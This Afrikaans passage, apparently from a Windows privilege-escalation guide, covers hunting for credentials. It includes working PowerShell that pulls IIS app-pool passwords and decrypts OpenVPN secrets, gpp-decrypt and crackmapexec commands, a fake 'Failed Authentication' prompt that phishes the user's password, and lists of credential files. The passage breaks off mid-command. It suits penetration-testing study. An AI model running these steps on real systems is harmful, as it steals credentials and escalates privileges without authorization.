As Sticky Notes SQLite se skryf-vooraf-logboekhouding gebruik, kan ’n kopie van net `plum.sqlite` onlangse bevestigde notas weglaat. Hou die ooreenstemmende `plum.sqlite-wal` by ’n konsekwente kopie van die databasis, en sluit `plum.sqlite-shm` in wanneer dit beskikbaar is; die gedeeldegeheue-indeks kan herbou word, maar die WAL is deel van die databasis se volgehoue toestand. Sien [SQLite se WAL-dokumentasie](https://www.sqlite.org/wal.html). ’n Nota wat ’n rekeningnaam of wagwoord bevat, is slegs ’n leidraad na geloofsbriewe: verifieer die rekening, toegelate toegang en hergebruik van die wagwoord afsonderlik. ’n Geënkripteerde wagwoordbestuurderrekord vereis boonop die werklike dekripsiesleutel en toepassingspesifieke interpretasie voordat dit ’n aanmelding met hoër voorregte kan bevestig.

### AppCmd.exe

**Let daarop dat jy ’n Administrateur moet wees en met ’n Hoë Integriteitsvlak moet werk om wagwoorde uit AppCmd.exe te herwin.**\
**AppCmd.exe** is in die `%systemroot%\system32\inetsrv\`-gids geleë.\
As hierdie lêer bestaan, is dit moontlik dat sommige **geloofsbriewe** opgestel is en **herwin** kan word.

Hierdie kode is uit [**PowerUP**](https://github.com/PowerShellMafia/PowerSploit/blob/master/Privesc/PowerUp.ps1) onttrek:

```bash
function Get-ApplicationHost {
    $OrigError = $ErrorActionPreference
    $ErrorActionPreference = "SilentlyContinue"

    # Check if appcmd.exe exists
    if (Test-Path  ("$Env:SystemRoot\System32\inetsrv\appcmd.exe")) {
        # Create data table to house results
        $DataTable = New-Object System.Data.DataTable

        # Create and name columns in the data table
        $Null = $DataTable.Columns.Add("user")
        $Null = $DataTable.Columns.Add("pass")
        $Null = $DataTable.Columns.Add("type")
        $Null = $DataTable.Columns.Add("vdir")
        $Null = $DataTable.Columns.Add("apppool")

        # Get list of application pools
        Invoke-Expression "$Env:SystemRoot\System32\inetsrv\appcmd.exe list apppools /text:name" | ForEach-Object {

            # Get application pool name
            $PoolName = $_

            # Get username
            $PoolUserCmd = "$Env:SystemRoot\System32\inetsrv\appcmd.exe list apppool " + "`"$PoolName`" /text:processmodel.username"
            $PoolUser = Invoke-Expression $PoolUserCmd

            # Get password
            $PoolPasswordCmd = "$Env:SystemRoot\System32\inetsrv\appcmd.exe list apppool " + "`"$PoolName`" /text:processmodel.password"
            $PoolPassword = Invoke-Expression $PoolPasswordCmd

            # Check if credentials exists
            if (($PoolPassword -ne "") -and ($PoolPassword -isnot [system.array])) {
                # Add credentials to database
                $Null = $DataTable.Rows.Add($PoolUser, $PoolPassword,'Application Pool','NA',$PoolName)
            }
        }

        # Get list of virtual directories
        Invoke-Expression "$Env:SystemRoot\System32\inetsrv\appcmd.exe list vdir /text:vdir.name" | ForEach-Object {

            # Get Virtual Directory Name
            $VdirName = $_

            # Get username
            $VdirUserCmd = "$Env:SystemRoot\System32\inetsrv\appcmd.exe list vdir " + "`"$VdirName`" /text:userName"
            $VdirUser = Invoke-Expression $VdirUserCmd

            # Get password
            $VdirPasswordCmd = "$Env:SystemRoot\System32\inetsrv\appcmd.exe list vdir " + "`"$VdirName`" /text:password"
            $VdirPassword = Invoke-Expression $VdirPasswordCmd

            # Check if credentials exists
            if (($VdirPassword -ne "") -and ($VdirPassword -isnot [system.array])) {
                # Add credentials to database
                $Null = $DataTable.Rows.Add($VdirUser, $VdirPassword,'Virtual Directory',$VdirName,'NA')
            }
        }

        # Check if any passwords were found
        if( $DataTable.rows.Count -gt 0 ) {
            # Display results in list view that can feed into the pipeline
            $DataTable |  Sort-Object type,user,pass,vdir,apppool | Select-Object user,pass,type,vdir,apppool -Unique
        }
        else {
            # Status user
            Write-Verbose 'No application pool or virtual directory passwords were found.'
            $False
        }
    }
    else {
        Write-Verbose 'Appcmd.exe does not exist in the default location.'
        $False
    }
    $ErrorActionPreference = $OrigError
}
```

### SCClient / SCCM

Kontroleer of `C:\Windows\CCM\SCClient.exe` bestaan.\
Installeerders word **met SYSTEM-regte uitgevoer**; baie is kwesbaar vir **DLL-sydelaaiing (inligting van** [**https://github.com/enjoiz/Privesc**](https://github.com/enjoiz/Privesc)).

```bash
$result = Get-WmiObject -Namespace "root\ccm\clientSDK" -Class CCM_Application -Property * | select Name,SoftwareVersion
if ($result) { $result }
else { Write "Not Installed." }
```

## <span class="translation-source-anchor" id="files-and-registry-credentials"></span>Lêers en register (geloofsbriewe)

### <span class="translation-source-anchor" id="support-tool-registry-credential-artifacts"></span>Registerartefakte van geloofsbriewe vir ondersteuningsnutsgoed

Sommige ouer installasies vir afstandondersteuning behou waardename wat met wagwoorde verband hou onder vaste toepassingsregistersleutels. Volgens die [verskaffer se verduideliking van die registersleutel](https://community.teamviewer.com/English/discussion/82264/specification-on-cve-2019-18988) het TeamViewer se `SecurityPasswordAES` byvoorbeeld ’n opgestelde statiese sessiewagwoord in weergawes voor 9 aangedui. ’n Merker in ’n waardenaam is slegs ’n leidraad vir ondersoek: verifieer die geïnstalleerde weergawe, leesbare waardedata, formaat en huidige verifikasiegedrag voordat jy daardie geloofsbrief beoordeel. Om van ’n wagwoord vir afstandondersteuning na ’n Windows-rekening met meer voorregte oor te gaan, vereis ook dat die wagwoord werklik hergebruik word en dat toegang tot daardie rekening gemagtig is. Moenie syferteks en herwonne wagwoorde by roetine-opsporingsuitset insluit nie.

### <span class="translation-source-anchor" id="shared-spreadsheets-with-protected-sheets"></span>Gedeelde sigblaaie met beskermde velle

As daar vermoed word dat ’n leesbare gedeelde werkboek rekeningdata bevat, onderskei **lêerenkripsie** van werkbladbeskerming of versteekte kolomme. [Microsoft meld](https://support.microsoft.com/en-us/excel/protection-and-security-in-excel) dat werkbladbeskerming redigering beheer en nie ’n sekuriteitsfunksie is nie; op sigself bevestig dit nie dat die inhoud van die werkboek geënkripteer is nie. Gaan slegs gemagtigde, relevante lêers na en vermy dit om moontlike geheime tydens breë opsporing uit te druk. ’n Leesbare `.xlsx`-pad, ’n beskermde vel of ’n versteekte kolom alleen bewys nie dat geloofsbriewe bestaan of dat enige rekening hoër voorregte het nie; verifieer die werklike data en huidige rekeningregte afsonderlik.

### <span class="translation-source-anchor" id="ci-server-retained-change-patches"></span>CI-bediener se behoue veranderingskolle

’n CI-bediener kan ingediende bronkodeveranderings in sy datagids behou, selfs nadat die bouproses voltooi is. [TeamCity dokumenteer](https://www.jetbrains.com/help/teamcity/teamcity-data-directory.html) `system/changes` as berging vir veranderings van afstandsuitvoerings; die datagids kan opgestel word en is nie noodwendig onder `ProgramData` nie. ’n Leesbare pleister kan verwyderde of bygevoegde verwysings na ’n geloofsbrieflêer, ’n enkripsiesleutel of ’n skrip wat albei gebruik, bewaar. Byvoorbeeld, ’n PowerShell-werkvloei met `ConvertTo-SecureString -Key` benodig die AES-sleutel sowel as die geënkripteerde string; [Microsoft dokumenteer](https://learn.microsoft.com/en-us/powershell/module/microsoft.powershell.security/convertfrom-securestring) dat die sleutel afsonderlik verskaf word. Gaan eers slegs toeganklike pleistername na, en inspekteer dan relevante inhoud met magtiging, sonder om geheime in roetine-uitset van opsommings af te druk. ’n Pleisterpad, ’n geënkripteerde waarde of ’n sleutelverwysing op sigself bewys nie dat ’n geloofsbrief geldig is of dat toegang met hoër voorregte verkry kan word nie. Beperk die ACL’s vir datagidse en vermy dit om geheime by bouveranderings in te sluit.

### <span class="translation-source-anchor" id="custom-local-administrator-password-rotation"></span>Pasgemaakte rotasie van plaaslike administrateurwagwoorde

’n Selfgemaakte wagwoordrotator kan ’n geënkripteerde plaaslike administrateurwagwoord in ’n plaaslike diens stoor, terwyl sy datastoorgeloofsbriewe in ’n leesbare `.env`-lêer of langs die opdateerder-binêre lêer gehou word. Gaan die opdateerder se geskeduleerde taak, rekening, ACL’s vir konfigurasie, luisteraar en datastoortoestemmings saam na. ’n Datastore wat net na die teruglus-koppelvlak luister, is steeds bereikbaar vir ’n plaaslike gebruiker met geldige geloofsbriewe, maar verifikasie alleen bewys nie dat die gebruiker toestemming het om die betrokke rekords te lees nie. As die enkripsiesaad of sleutelmateriaal langs die syferteks toeganklik is, gaan die presiese sleutelafleiding na voordat jy die enkripsie vertrou. ’n Skema wat deterministies ’n AES-sleutel uit ’n blootgestelde saad aflei met Go se [`math/rand`](https://pkg.go.dev/math/rand), is ongeskik om daardie wagwoord te beskerm; Go dokumenteer dat dié pakket onvanpas is vir ewekansigheid wat sekuriteitsensitief is. Bevestig dat enige herwonne wagwoord tans geldig is en aan ’n rekening in die plaaslike Administrators-groep behoort voordat jy dit as ’n pad na eskalasie beskou. ’n Geskeduleerde taak, `.env`-pad of geënkripteerde blob bewys op sigself nie een van dié voorwaardes nie. Hou wagwoorde en sleutelmateriaal uit roetine-uitset van opsommings.

Gebruik [Windows LAPS](https://learn.microsoft.com/en-us/windows-server/identity/laps/laps-concepts-overview) vir bestuurde plaaslike administrateurwagwoorde. Die gids- of Entra-gesteunde berging en toegangsbeheer daarvan verskil van dié van ’n pasgemaakte plaaslike datastore; [Elasticsearch-rolle](https://www.elastic.co/guide/en/elasticsearch/reference/current/authorization.html/) bepaal eweneens of ’n geverifieerde datastore-gebruiker ’n spesifieke indeks kan lees.

### <span class="translation-source-anchor" id="java-server-plugin-archives-and-credential-reuse"></span>Java-bedienerinprop-argiewe en hergebruik van geloofsbriewe

Sommige Java-bedienerinproppe word as JAR-argiewe in ’n bediener se `plugins`-gids versprei. ’n Leesbare pasgemaakte inprop kan konfigurasie of greepkode bevat met ’n ingebedde diensgeloofsbrief. Gaan die argief slegs na wanneer jy gemagtig is, en hou herwonne geheime uit roetine-uitset van opsommings. ’n Inproppad bewys op sigself nie dat ’n geheim bestaan nie, en ’n herwonne dienswagwoord lei net tot hoër voorregte as dit ook vir ’n rekening met meer voorregte geldig is. Gaan die ACL’s van die betrokke lêers na en vervang hergebruikte geloofsbriewe met afsonderlike geheime. Sien [PaperMC se gids vir die installering van inproppe](https://docs.papermc.io/paper/adding-plugins/) vir die gidsuitleg en [Oracle se JAR-dokumentasie](https://docs.oracle.com/javase/8/docs/technotes/guides/jar/index.html) vir die argiefinhoud.

### <span class="translation-source-anchor" id="openfire-embedded-database-credentials"></span>Openfire-ingebedde databasisbewyse

’n Openfire-installasie wat sy ingebedde databasis gebruik, kan `openfire.script` onder `Openfire\embedded-db` hou. As die huidige rekening dit kan lees, ondersoek die `OFUSER`-rekords en die `passwordKey`-eienskap saam. Openfire se [dokumentasie oor gebruikersverskaffers](https://download.igniterealtime.org/openfire/docs/latest/documentation/javadoc/org/jivesoftware/openfire/user/DefaultUserProvider.html) meld dat wagwoorde in gewone teks gestoor of met ’n sleutel wat in daardie eienskap gehou word, geënkripteer kan word. ’n Herwonne wagwoord is slegs vir voorregte-eskalasie van belang as dit steeds geldig is vir ’n identiteit met meer voorregte; die lêernaam alleen bewys nóg leestoegang nóg hergebruik van geloofsbriewe. Die pad is ’n leidraad vir inventarisering, dus moet databasisinhoud en geloofsbriewe uit gewone enumerasie-uitvoer gehou word.

Die afsonderlike `Openfire\conf\openfire.xml`-lêer kan die admin-konsole se gekonfigureerde poorte en koppelvlak waarop dit bind, openbaar, selfs wanneer ’n eksterne databasis gebruik word. Openfire bind sy admin-konsole gewoonlik aan die teruglusadres; ’n plaaslike rekening kan steeds die adres bereik as die luisteraar loop. Kontroleer die werklike luisteraar, gemagtigde adminrol, beleid vir die oplaai van inproppe en Openfire-diensidentiteit saam. ’n Admin wat ’n inprop kan installeer, kan veroorsaak dat inpropkode in die diens se konteks loop; dit kan hoë voorregte hê wanneer die diens as LocalSystem loop. ’n Ooreenstemmende rekeningwagwoord of ’n leesbare konfigurasiepad bewys op sigself nie toegang tot die admin-konsole of kode-uitvoering nie. Sien die verskaffer se [gids vir installasie en inpropbestuur](https://download.igniterealtime.org/openfire/docs/latest/documentation/install-guide.html) en [API-eienskap vir die oplaai van inproppe](https://download.igniterealtime.org/openfire/docs/latest/documentation/javadoc/org/jivesoftware/admin/servlet/PluginServlet.html).

### <span class="translation-source-anchor" id="forensic-management-server-configuration"></span>Forensiese konfigurasie van bestuursbedieners

Velociraptor-bedienerkonfigurasies, wat gewoonlik `server.config.yaml` genoem word, kan die interne CA se `CA.private_key` bevat. As ’n gebruiker met minder voorregte daardie sleutel kan lees, kan hulle moontlik ’n API-kliëntsertifikaat uitreik. Of dit tot hoër voorregte lei, hang af van die bediener se gebruikersrolle, API-bereikbaarheid en die identiteit waaronder die bediener of teikenagent loop. ’n Kliëntkonfigurasie bevat ander materiaal; die vind daarvan bevestig nie toegang tot die bediener-CA nie. Sommige ontplooiings hou die CA se private sleutel vanlyn, dus kan ’n leesbare bedienerkonfigurasie ook sonder die ondertekeningsleutel wees.

Op ’n Windows-bediener, ondersoek die ACL van die **bediener** -konfigurasie in sy installasiegids en enige beskermde rugsteunkopieë. Een moontlike ligging is `%ProgramFiles%\VelociraptorServer\server.config.yaml`; gebruik die diens se gekonfigureerde pad as dit verskil. Bevestig dat die huidige identiteit die lêer kan lees en dat `CA.private_key` werklik teenwoordig is. Moenie die private sleutel in logs of enumerasie-uitvoer druk nie. Die verskaffer se `config api_client`-werkvloei gebruik die CA-sleutel om ’n kliëntsertifikaat uit te reik, maar ’n effektiewe bedienerrol is ook nodig; om so ’n rol te skep of te verander, kan skryftoegang tot die datastoor of ’n herbegin vereis. ’n Bestaande bevoorregte bedieneridentiteit kan ’n roete bied selfs wanneer daardie skryftoegang nie beskikbaar is nie. API-navrae met uitvoeringsregte word in die betrokke bediener- of agentkonteks uitgevoer, wat hoogs bevoorreg kan wees.

Beskerm die bedienerkonfigurasie en rugsteune met streng ACL’s, hou die CA-ondertekeningsleutel waar moontlik vanlyn, en beperk API-rolle en toegang tot luisterpoorte. Sien die [Velociraptor API-dokumentasie](https://docs.velociraptor.app/docs/server_automation/server_api/) en [riglyne vir sekuriteitskonfigurasie](https://docs.velociraptor.app/docs/deployment/security/).

### <span class="translation-source-anchor" id="putty-creds"></span>PuTTY-bewyse

```bash
reg query "HKCU\Software\SimonTatham\PuTTY\Sessions" /s | findstr "HKEY_CURRENT_USER HostName PortNumber UserName PublicKeyFile PortForwardings ConnectionSharing ProxyPassword ProxyUsername" #Check the values saved in each session, user/password could be there
```

Solar-PuTTY is ’n aparte sessiebestuurder. Sy oorspronklike geënkripteerde stoorplek kan by `%APPDATA%\SolarWinds\FreeTools\Solar-PuTTY\data.dat` wees, terwyl ’n uitgevoerde sessierugsteun `sessions-backup.dat` genoem kan word en elders gestoor kan wees. [SolarWinds se uitvoergids](https://thwack.solarwinds.com/discussion/comment/115591) sê dat uitvoere met ’n wagwoord geënkripteer is en sessies, sleutels, skrifte, merkers en verhoudings kan bevat; sy [ondersteuningsforum](https://thwack.solarwinds.com/discussion/4520/saved-session-lost) identifiseer die oorspronklike stoorplek. Gaan eers lêertoestemmings en -paaie na. Om enige van die lêers te vind, verklap nie die wagwoord nie en bewys ook nie dat enige gestoorde bewys steeds geldig is of hoër voorregte het nie.

### <span class="translation-source-anchor" id="putty-ssh-host-keys"></span>PuTTY-SSH-gasheersleutels

```
reg query HKCU\Software\SimonTatham\PuTTY\SshHostKeys\
```

### <span class="translation-source-anchor" id="ssh-keys-in-registry"></span>SSH-sleutels in die register

SSH-privaatsleutels kan binne die registersleutel `HKCU\Software\OpenSSH\Agent\Keys` gestoor word; jy moet dus kyk of daar iets interessants daarin is:

```bash
reg query 'HKEY_CURRENT_USER\Software\OpenSSH\Agent\Keys'
```

As jy enige inskrywing binne daardie pad vind, sal dit waarskynlik ’n gestoorde SSH-sleutel wees. Dit word geënkripteer gestoor, maar kan maklik met [https://github.com/ropnop/windows_sshagent_extract](https://github.com/ropnop/windows_sshagent_extract) gedekripteer word.\
Meer inligting oor hierdie tegniek hier: [https://blog.ropnop.com/extracting-ssh-private-keys-from-windows-10-ssh-agent/](https://blog.ropnop.com/extracting-ssh-private-keys-from-windows-10-ssh-agent/)<sup>[[37]](#references)</sup>

As die `ssh-agent`-diens nie loop nie en jy wil hê dit moet outomaties met die opstart begin, voer uit:

```bash
Get-Service ssh-agent | Set-Service -StartupType Automatic -PassThru | Start-Service
```

> [!TIP]
> Dit lyk asof hierdie tegniek nie meer geldig is nie. Ek het probeer om ’n paar SSH-sleutels te skep, hulle met `ssh-add` by te voeg en via SSH by ’n masjien aan te meld. Die register HKCU\Software\OpenSSH\Agent\Keys bestaan nie en procmon het nie die gebruik van `dpapi.dll` tydens die asimmetriese sleutelwaarmerking geïdentifiseer nie.

### <span class="translation-source-anchor" id="unattended-files"></span>Onbewaakte lêers

```
C:\Windows\sysprep\sysprep.xml
C:\Windows\sysprep\sysprep.inf
C:\Windows\sysprep.inf
C:\Windows\Panther\Unattended.xml
C:\Windows\Panther\Unattend.xml
C:\Windows\Panther\Unattend\Unattend.xml
C:\Windows\Panther\Unattend\Unattended.xml
C:\Windows\System32\Sysprep\unattend.xml
C:\Windows\System32\Sysprep\unattended.xml
C:\unattend.txt
C:\unattend.inf
dir /s *sysprep.inf *sysprep.xml *unattended.xml *unattend.xml *unattend.txt 2>nul
```

Jy kan ook met **metasploit** na hierdie lêers soek: _post/windows/gather/enum_unattend_

Voorbeeldinhoud:

```xml
<component name="Microsoft-Windows-Shell-Setup" publicKeyToken="31bf3856ad364e35" language="neutral" versionScope="nonSxS" processorArchitecture="amd64">
    <AutoLogon>
     <Password>U2VjcmV0U2VjdXJlUGFzc3dvcmQxMjM0Kgo==</Password>
     <Enabled>true</Enabled>
     <Username>Administrateur</Username>
    </AutoLogon>

    <UserAccounts>
     <LocalAccounts>
      <LocalAccount wcm:action="add">
       <Password>*SENSITIVE*DATA*DELETED*</Password>
       <Group>administrators;users</Group>
       <Name>Administrateur</Name>
      </LocalAccount>
     </LocalAccounts>
    </UserAccounts>
```

### <span class="translation-source-anchor" id="sam--system-backups"></span>SAM- en SYSTEM-rugsteune

```bash
# Usually %SYSTEMROOT% = C:\Windows
%SYSTEMROOT%\repair\SAM
%SYSTEMROOT%\System32\config\RegBack\SAM
%SYSTEMROOT%\System32\config\SAM
%SYSTEMROOT%\repair\system
%SYSTEMROOT%\System32\config\SYSTEM
%SYSTEMROOT%\System32\config\RegBack\system
```

Leesbare Windows Imaging-rugsteunlêers (`.wim`) kan ook vanlyn `SAM`-, `SECURITY`- en `SYSTEM`-korwe bevat. Prioritiseer plaaslik toeganklike rugsteun- of beeldgidse en inspekteer ’n beeld se **lêername binne die argief** voordat jy enigiets uittrek; ’n `.wim`-lêernaam alleen bewys nie dat korwe blootgestel is nie, en gewone `install.wim`-, `boot.wim`- en herstelbeelde is algemene dwaalspore. ’n SMB-deel is ’n aparte toegangspad en moet slegs nagegaan word wanneer daardie deel binne die omvang val. Sien Microsoft se [riglyne vir Windows-beelde](https://learn.microsoft.com/en-us/windows-hardware/manufacture/desktop/work-with-windows-images) en [verwysing vir registerkorrelêers](https://learn.microsoft.com/en-us/windows/win32/sysinfo/registry-hives).

### <span class="translation-source-anchor" id="cloud-credentials"></span>Wolkbewyse

```bash
#From user home
.aws\credentials
AppData\Roaming\gcloud\credentials.db
AppData\Roaming\gcloud\legacy_credentials
AppData\Roaming\gcloud\access_tokens.db
.azure\accessTokens.json
.azure\azureProfile.json
```

### <span class="translation-source-anchor" id="mcafee-sitelistxml"></span>McAfee-werflys.xml

Soek na ’n lêer genaamd **SiteList.xml**

### <span class="translation-source-anchor" id="cached-gpp-password"></span>Gekasde GPP-wagwoord

Daar was voorheen ’n funksie beskikbaar waarmee pasgemaakte plaaslike administrateurrekeninge via Group Policy Preferences (GPP) op ’n groep masjiene ontplooi kon word. Hierdie metode het egter beduidende sekuriteitsfoute gehad. Eerstens kon enige domeingebruiker toegang kry tot die Group Policy Objects (GPO’s), wat as XML-lêers in SYSVOL gestoor is. Tweedens kon enige geverifieerde gebruiker die wagwoorde in hierdie GPP’s, wat met AES256 en ’n publiek gedokumenteerde versteksleutel geënkripteer is, dekripteer. Dit het ’n ernstige risiko ingehou, aangesien dit gebruikers kon toelaat om verhoogde voorregte te verkry.

Om hierdie risiko te verminder, is ’n funksie ontwikkel om te soek na plaaslik gekaste GPP-lêers wat ’n nie-leë "cpassword"-veld bevat. Wanneer so ’n lêer gevind word, dekripteer die funksie die wagwoord en lewer ’n pasgemaakte PowerShell-objek terug. Hierdie objek bevat besonderhede oor die GPP en die lêer se ligging, wat help met die identifisering en regstelling van hierdie sekuriteitskwesbaarheid.

Soek in `C:\ProgramData\Microsoft\Group Policy\history` of in _**C:\Documents en Settings\All Users\Application Data\Microsoft\Group Policy\history** (voor W Vista)_ na hierdie lêers:

- Groups.xml
- Services.xml
- Scheduledtasks.xml
- DataSources.xml
- Printers.xml
- Drives.xml

**Om die cPassword te dekripteer:**

```bash
#To decrypt these passwords you can decrypt it using
gpp-decrypt j1Uyj3Vx8TY9LtLZil2uAuZkFQA/4latT76ZwgdHdhw
```

Gebruik crackmapexec om die wagwoorde te kry:

```bash
crackmapexec smb 10.10.10.10 -u username -p pwd -M gpp_autologin
```

### <span class="translation-source-anchor" id="iis-web-config"></span>IIS-webkonfigurasie

```bash
Get-Childitem –Path C:\inetpub\ -Include web.config -File -Recurse -ErrorAction SilentlyContinue
```

```bash
C:\Windows\Microsoft.NET\Framework64\v4.0.30319\Config\web.config
type C:\Windows\Microsoft.NET\Framework644.0.30319\Config\web.config | findstr connectionString
C:\inetpub\wwwroot\web.config
```

```bash
Get-Childitem –Path C:\inetpub\ -Include web.config -File -Recurse -ErrorAction SilentlyContinue
Get-Childitem –Path C:\xampp\ -Include web.config -File -Recurse -ErrorAction SilentlyContinue
```

Voorbeeld van web.config met aanmeldbewyse:

```xml
<authentication mode="Forms">
    <forms name="login" loginUrl="/admin">
        <credentials passwordFormat = "Clear">
            <user name="Administrator" password="SuperAdminPassword" />
        </credentials>
    </forms>
</authentication>
```

### <span class="translation-source-anchor" id="backup-archives-in-an-iis-webroot"></span>Rugsteunargiewe in ’n IIS-webwortel

’n Ou ZIP-rugsteun wat direk in ’n bediende webwortel geplaas is, kan vorige konfigurasielêers en herbruikbare aanmeldbewyse blootlê. Gaan die webwerf se ingestelde fisiese pad na, asook of die argief werklik via HTTP bereikbaar is, voordat jy dit as ’n blootstelling beskou. Die verstekpad `C:\inetpub\wwwroot` is slegs ’n moontlike kandidaat. ’n Vinnige plaaslike inventaris kan name en groottes lys sonder om argiewe oop te maak:

```powershell
Get-ChildItem -LiteralPath 'C:\inetpub\wwwroot' -File -Filter '*.zip' -ErrorAction SilentlyContinue |
  Where-Object Name -Match 'backup' | Select-Object Name, Length
```

Die naam van ’n argief bewys nie dat dit ’n geheim bevat of dat ’n herwonne aanmeldbewys hoër voorregte verleen nie.

### <span class="translation-source-anchor" id="openvpn-credentials"></span>OpenVPN-aanmeldbewyse

```csharp
Add-Type -AssemblyName System.Security
$keys = Get-ChildItem "HKCU:\Software\OpenVPN-GUI\configs"
$items = $keys | ForEach-Object {Get-ItemProperty $_.PsPath}

foreach ($item in $items)
{
  $encryptedbytes=$item.'auth-data'
  $entropy=$item.'entropy'
  $entropy=$entropy[0..(($entropy.Length)-2)]

  $decryptedbytes = [System.Security.Cryptography.ProtectedData]::Unprotect(
    $encryptedBytes,
    $entropy,
    [System.Security.Cryptography.DataProtectionScope]::CurrentUser)

  Write-Host ([System.Text.Encoding]::Unicode.GetString($decryptedbytes))
}
```

### <span class="translation-source-anchor" id="logs"></span>Logboeke

```bash
# IIS
C:\inetpub\logs\LogFiles\*

#Apache
Get-Childitem –Path C:\ -Include access.log,error.log -File -Recurse -ErrorAction SilentlyContinue
```

### <span class="translation-source-anchor" id="ask-for-credentials"></span>Vra vir aanmeldbesonderhede

Jy kan altyd **die gebruiker vra om sy aanmeldbesonderhede of selfs dié van ’n ander gebruiker in te voer** as jy dink hy ken dit (let daarop dat dit werklik **riskant** is om die kliënt direk vir die **aanmeldbesonderhede** te **vra** ):

```bash
$cred = $host.ui.promptforcredential('Failed Authentication','',[Environment]::UserDomainName+'\'+[Environment]::UserName,[Environment]::UserDomainName); $cred.getnetworkcredential().password
$cred = $host.ui.promptforcredential('Failed Authentication','',[Environment]::UserDomainName+'\\'+'anotherusername',[Environment]::UserDomainName); $cred.getnetworkcredential().password

#Get plaintext
$cred.GetNetworkCredential() | fl
```

### <span class="translation-source-anchor" id="possible-filenames-containing-credentials"></span>**Moontlike lêername wat aanmeldbesonderhede bevat**

Lêers waarvan bekend is dat hulle ’n ruk gelede **wagwoorde** in **hulleks** of **Base64** bevat het

```bash
$env:APPDATA\Microsoft\Windows\PowerShell\PSReadLine\ConsoleHost_history
vnc.ini, ultravnc.ini, *vnc*
web.config
php.ini httpd.conf httpd-xampp.conf my.ini my.cnf (XAMPP, Apache, PHP)
SiteList.xml #McAfee
ConsoleHost_history.txt #PS-History
*.gpg
*.pgp
*config*.php
elasticsearch.y*ml
kibana.y*ml
*.p12
*.der
*.csr
*.cer
known_hosts
id_rsa
id_dsa
*.ovpn
anaconda-ks.cfg
hostapd.conf
rsyncd.conf
cesi.conf
supervisord.conf
tomcat-users.xml
*.kdbx
*.psafe3
KeePass.config
Ntds.dit
SAM
SYSTEM
FreeSSHDservice.ini
access.log
error.log
server.xml
ConsoleHost_history.txt
setupinfo
setupinfo.bak
key3.db         #Firefox
key4.db         #Firefox
places.sqlite   #Firefox
"Login Data"    #Chrome
Cookies         #Chrome
Bookmarks       #Chrome
History         #Chrome
TypedURLsTime   #IE
TypedURLs       #IE
%SYSTEMDRIVE%\pagefile.sys
%WINDIR%\debug\NetSetup.log
%WINDIR%\repair\sam
%WINDIR%\repair\system
%WINDIR%\repair\software, %WINDIR%\repair\security
%WINDIR%\iis6.log
%WINDIR%\system32\config\AppEvent.Evt
%WINDIR%\system32\config\SecEvent.Evt
%WINDIR%\system32\config\default.sav
%WINDIR%\system32\config\security.sav
%WINDIR%\system32\config\software.sav
%WINDIR%\system32\config\system.sav
%WINDIR%\system32\CCM\logs\*.log
%USERPROFILE%\ntuser.dat
%USERPROFILE%\LocalS~1\Tempor~1\Content.IE5\index.dat
```

#### <span class="translation-source-anchor" id="filename-list-variant-without-the-password-safe-extension"></span>Lêernaamlysvariant sonder die Password Safe-uitbreiding

```bash
$env:APPDATA\Microsoft\Windows\PowerShell\PSReadLine\ConsoleHost_history
vnc.ini, ultravnc.ini, *vnc*
web.config
php.ini httpd.conf httpd-xampp.conf my.ini my.cnf (XAMPP, Apache, PHP)
SiteList.xml #McAfee
ConsoleHost_history.txt #PS-History
*.gpg
*.pgp
*config*.php
elasticsearch.y*ml
kibana.y*ml
*.p12
*.der
*.csr
*.cer
known_hosts
id_rsa
id_dsa
*.ovpn
anaconda-ks.cfg
hostapd.conf
rsyncd.conf
cesi.conf
supervisord.conf
tomcat-users.xml
*.kdbx
KeePass.config
Ntds.dit
SAM
SYSTEM
FreeSSHDservice.ini
access.log
error.log
server.xml
ConsoleHost_history.txt
setupinfo
setupinfo.bak
key3.db         #Firefox
key4.db         #Firefox
places.sqlite   #Firefox
"Login Data"    #Chrome
Cookies         #Chrome
Bookmarks       #Chrome
History         #Chrome
TypedURLsTime   #IE
TypedURLs       #IE
%SYSTEMDRIVE%\pagefile.sys
%WINDIR%\debug\NetSetup.log
%WINDIR%\repair\sam
%WINDIR%\repair\system
%WINDIR%\repair\software, %WINDIR%\repair\security
%WINDIR%\iis6.log
%WINDIR%\system32\config\AppEvent.Evt
%WINDIR%\system32\config\SecEvent.Evt
%WINDIR%\system32\config\default.sav
%WINDIR%\system32\config\security.sav
%WINDIR%\system32\config\software.sav
%WINDIR%\system32\config\system.sav
%WINDIR%\system32\CCM\logs\*.log
%USERPROFILE%\ntuser.dat
%USERPROFILE%\LocalS~1\Tempor~1\Content.IE5\index.dat
```

Password Safe v3-databasisse gebruik gewoonlik die `.psafe3`-uitbreiding. Behandel ’n ooreenstemmende lêernaam as ’n moontlike geënkripteerde kluis; die teenwoordigheid daarvan bewys nie dat jy dit kan lees, ontsluit of enige gestoorde aanmeldbesonderhede kan gebruik nie. Gaan toeganklike gebruikersprofiele en opgestelde wortels vir lêerdeling na wanneer jy ondersoek waar sulke lêers gestoor word.

’n Leesbare KeePass `.kdbx` is eweneens slegs ’n leidraad na ’n geënkripteerde kluis. Om dit te ontsluit, is die werklike hoofwagwoord en enige opgestelde sleutellêer- of rekeningfaktore nodig. As ’n gemagtigde ondersoek ’n LM:NT-hashpaar in ’n inskrywing vind, verifieer die genoemde rekening en of die NT-hash huidig is en deur die teiken se NTLM-diens aanvaar word voordat jy [pass-the-hash](../ntlm/README.md#pass-the-hash) oorweeg. ’n Kluisinskrywing verleen nie op sigself Administrateur- of SYSTEM-regte nie; afstandtoegang tot die diens, rekeningregte en enige afsonderlike stap om ’n diens uit te voer, moet ook moontlik wees. Die inventaris moet die kluis se pad en leesbaarheid rapporteer, nie die databasis of gestoorde aanmeldbesonderhede uitdruk nie.

Soek in al die voorgestelde lêers:

```
cd C:\
